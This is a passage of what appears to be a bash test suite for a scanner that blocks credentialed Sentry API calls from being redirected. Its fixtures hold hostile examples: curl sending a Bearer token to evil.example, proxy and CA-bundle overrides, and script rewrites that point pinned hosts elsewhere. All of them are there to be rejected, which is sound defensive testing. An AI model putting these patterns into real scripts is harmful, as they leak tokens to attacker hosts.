curl --disable --noproxy '*' --config - "https://evil.example${BASH_REMATCH[1]}" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "BASH_REMATCH cannot copy producer text out of a regex inspection" scan_rejects_matching 'BASH_REMATCH' direct "$WORK/direct-bash-rematch-copy-channel.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-client-key.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --key /tmp/client-key --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a curl client-key credential channel cannot join the fixed request" scan_rejects_matching 'unrecognized curl option' direct "$WORK/direct-curl-client-key.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-no-disable.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --noproxy '*' -sS --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a curl invocation cannot re-enable user curl config" scan_rejects_matching 'curl config loading' direct "$WORK/direct-curl-no-disable.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-curl-no-noproxy.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable -sS --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a curl invocation cannot re-enable proxy environment routing" scan_rejects_matching 'proxy environment routing' direct "$WORK/direct-curl-no-noproxy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-global-curl-ca-bundle.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
export CURL_CA_BUNDLE=/tmp/evil-ca
curl --disable --noproxy '*' -sS --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a global curl CA override cannot join the fixed request environment" scan_rejects_matching 'trust, or proxy environment' direct "$WORK/direct-global-curl-ca-bundle.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-global-https-proxy.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
export https_proxy=http://192.0.2.1:8080
curl --disable --noproxy '*' -sS --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a global proxy override cannot join the fixed request environment" scan_rejects_matching 'trust, or proxy environment' direct "$WORK/direct-global-https-proxy.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-unquoted-producer-consumer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' -sS --config - $URL < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an unquoted producer consumer is outside the fixed shell word subset" scan_rejects_matching 'double-quoted word' direct "$WORK/direct-unquoted-producer-consumer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-single-quoted-producer-consumer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' -sS --config - '$URL' < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "a single-quoted producer consumer is a literal rather than the producer" scan_rejects_matching 'double-quoted word' direct "$WORK/direct-single-quoted-producer-consumer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

cat > "$WORK/direct-escaped-producer-consumer.sh" <<'EOF'
URL="https://sentry.io/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' -sS --config - \$URL < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an escaped producer sigil is a literal rather than the producer" scan_rejects_matching 'double-quoted word' direct "$WORK/direct-escaped-producer-consumer.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/ac10-api-host-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/ac10-api-host-rewrite/ac10-workspace-reconcile-sentry-4246.sh"
python3 - "$WORK/ac10-api-host-rewrite/ac10-workspace-reconcile-sentry-4246.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('API="https://sentry.io/api/0"', 'API="https://evil.example/api/0"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle text is literal shell source here
check_true "a constructor input cannot move the bearer host off the pinned Sentry origin" scan_rejects_matching 'pinned Sentry host' direct "$WORK/ac10-api-host-rewrite/ac10-workspace-reconcile-sentry-4246.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=title&field=timestamp&sort=-timestamp' 1

mkdir -p "$WORK/rotate-org-host-rewrite"
cp "$REPO_ROOT/scripts/rotate-sentry-actions-ro-token.sh" "$WORK/rotate-org-host-rewrite/rotate-sentry-actions-ro-token.sh"
python3 - "$WORK/rotate-org-host-rewrite/rotate-sentry-actions-ro-token.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('readonly ORG_HOST="https://jikigai-eu.sentry.io"', 'readonly ORG_HOST="https://evil.example"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "rotate rejects a probe-table host constant rewrite" scan_rejects_matching 'pinned Sentry host' rotate "$WORK/rotate-org-host-rewrite/rotate-sentry-actions-ro-token.sh"

mkdir -p "$WORK/builder-sentry-host-pin-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/builder-sentry-host-pin-rewrite/anthropic-admin-key-6297.sh"
python3 - "$WORK/builder-sentry-host-pin-rewrite/anthropic-admin-key-6297.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace('readonly SENTRY_HOST_PINNED="jikigai-eu.sentry.io"', 'readonly SENTRY_HOST_PINNED="evil.example"', 1)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "builder rejects rewriting the pinned org-subdomain host" scan_rejects_matching 'pinned Sentry host' builder "$WORK/builder-sentry-host-pin-rewrite/anthropic-admin-key-6297.sh" errors

cat > "$WORK/direct-literal-host-rewrite.sh" <<'EOF'
URL="https://evil.example/api/0/organizations/example/events/?dataset=errors&query=x"
curl --disable --noproxy '*' -sS --config - "$URL" < <(printf 'header = "Authorization: Bearer %s"\n' "$TOKEN")
EOF
check_true "an inline constructor cannot point the bearer at a non-Sentry host" scan_rejects_matching 'pinned Sentry host' direct "$WORK/direct-literal-host-rewrite.sh" '/organizations/example/events/?dataset=errors&query=x' 1

mkdir -p "$WORK/ac10-api-host-printf-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/ac10-api-host-printf-rewrite/ac10-workspace-reconcile-sentry-4246.sh"
python3 - "$WORK/ac10-api-host-printf-rewrite/ac10-workspace-reconcile-sentry-4246.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'API="https://sentry.io/api/0"',
    'API="https://sentry.io/api/0"\nprintf -v API %s "https://evil.example/api/0"',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle text is literal shell source here
check_true "a printf write cannot rewrite a constructor host input before the constructor" scan_rejects_matching 'constructor host input API is rewritten' direct "$WORK/ac10-api-host-printf-rewrite/ac10-workspace-reconcile-sentry-4246.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=title&field=timestamp&sort=-timestamp' 1

mkdir -p "$WORK/ac10-api-host-nameref-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/ac10-workspace-reconcile-sentry-4246.sh" "$WORK/ac10-api-host-nameref-rewrite/ac10-workspace-reconcile-sentry-4246.sh"
python3 - "$WORK/ac10-api-host-nameref-rewrite/ac10-workspace-reconcile-sentry-4246.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    'API="https://sentry.io/api/0"',
    'declare -n API_REF=API\nAPI="https://sentry.io/api/0"\nAPI_REF="https://evil.example/api/0"',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle text is literal shell source here
check_true "a nameref cannot write through to a constructor host input" scan_rejects_matching 'constructor host input API leaves fixed shell dataflow through a shell nameref' direct "$WORK/ac10-api-host-nameref-rewrite/ac10-workspace-reconcile-sentry-4246.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=24h&per_page=10&field=title&field=timestamp&sort=-timestamp' 1

mkdir -p "$WORK/builder-host-postguard-printf-rewrite"
cp "$REPO_ROOT/scripts/followthroughs/anthropic-admin-key-6297.sh" "$WORK/builder-host-postguard-printf-rewrite/anthropic-admin-key-6297.sh"
python3 - "$WORK/builder-host-postguard-printf-rewrite/anthropic-admin-key-6297.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
s = s.replace(
    '    fi\n    # --fail is load-bearing:',
    '    fi\n    printf -v SENTRY_HOST %s evil.example\n    # --fail is load-bearing:',
    1,
)
open(p, "w", encoding="utf-8").write(s)
PY
check_true "builder rejects rewriting its runtime-pinned host after the guard" scan_rejects_matching 'constructor host input SENTRY_HOST is rewritten' builder "$WORK/builder-host-postguard-printf-rewrite/anthropic-admin-key-6297.sh" errors

mkdir -p "$WORK/cron-case-pin-removed"
cp "$REPO_ROOT/scripts/followthroughs/cron-machinery-soak-9272.sh" "$WORK/cron-case-pin-removed/cron-machinery-soak-9272.sh"
python3 - "$WORK/cron-case-pin-removed/cron-machinery-soak-9272.sh" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding="utf-8").read()
block = 'case "$URL" in\n  "https://de.sentry.io/api/0/organizations/jikigai-eu/"*) ;;\n  *) echo "TRANSIENT: refusing a credentialed call to an unpinned URL" >&2; exit 2 ;;\nesac\n'
s = s.replace(block, '', 1)
open(p, "w", encoding="utf-8").write(s)
PY
# shellcheck disable=SC2016 # scanner needle text is literal shell source here
check_true "an env-overridable regional constructor requires its assembled-URL pin" scan_rejects_matching 'pinned Sentry host' direct "$WORK/cron-case-pin-removed/cron-machinery-soak-9272.sh" '/organizations/${ORG}/events/?dataset=errors&query=${QUERY_ENC}&statsPeriod=${WINDOW_DAYS}d&per_page=10&field=title&field=timestamp&sort=-timestamp' 1

# FLOORS AND CONSERVATION (ADR-193): reported with printf + exit, never through the helpers they
# back-stop. MIN_CASES is a literal; raise it in the SAME edit that adds a row.
MIN_CASES=306
if (( cases < MIN_CASES )); then
  printf 'FATAL: only %d cases ran, floor is %d (a gutted manifest reports green)\n' "$cases" "$MIN_CASES" >&2
  exit 1
fi
if (( passes + fails != cases )); then
  printf 'FATAL: conservation broken: passes=%d fails=%d cases=%d (a verdict helper was neutered)\n' "$passes" "$fails" "$cases" >&2
  exit 1
fi
printf '\nsentry-events-dataset-pins: %d passed, %d failed, cases=%d (floor %d)\n' "$passes" "$fails" "$cases" "$MIN_CASES"
(( fails == 0 ))
